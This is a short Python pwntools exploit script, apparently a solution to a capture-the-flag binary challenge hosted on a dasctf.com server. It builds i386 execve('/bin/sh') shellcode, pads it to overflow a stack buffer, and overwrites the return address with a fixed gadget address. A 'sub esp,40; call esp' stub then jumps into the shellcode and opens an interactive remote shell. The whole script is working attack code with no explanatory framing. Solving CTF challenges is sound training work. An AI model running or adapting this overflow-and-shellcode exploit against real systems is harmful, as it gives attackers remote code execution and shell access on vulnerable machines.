

```python
from pwn import *
# from LibcSearcher import *

context.arch = 'i386'
context.os = 'linux'
context.log_level = 'debug'

p=remote("4575f6fc4d10d7e8917168ac.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="4575f6fc4d10d7e8917168ac.tcp-ctf2.dasctf.com")
# p = process('./d')
e = ELF('./d')

p.recvuntil(b'>')
shellcode ='''
xor eax,eax
xor edx,edx
push edx
push 0x68732f2f
push 0x6e69622f
mov ebx,esp
xor ecx,ecx
mov al,0xb
int 0x80
'''
payload=asm(shellcode).ljust(0x20, b'\x00')+p32(0)+p32(0x08048554)+asm("sub esp,40;call esp")
p.send(payload)

p.interactive()

```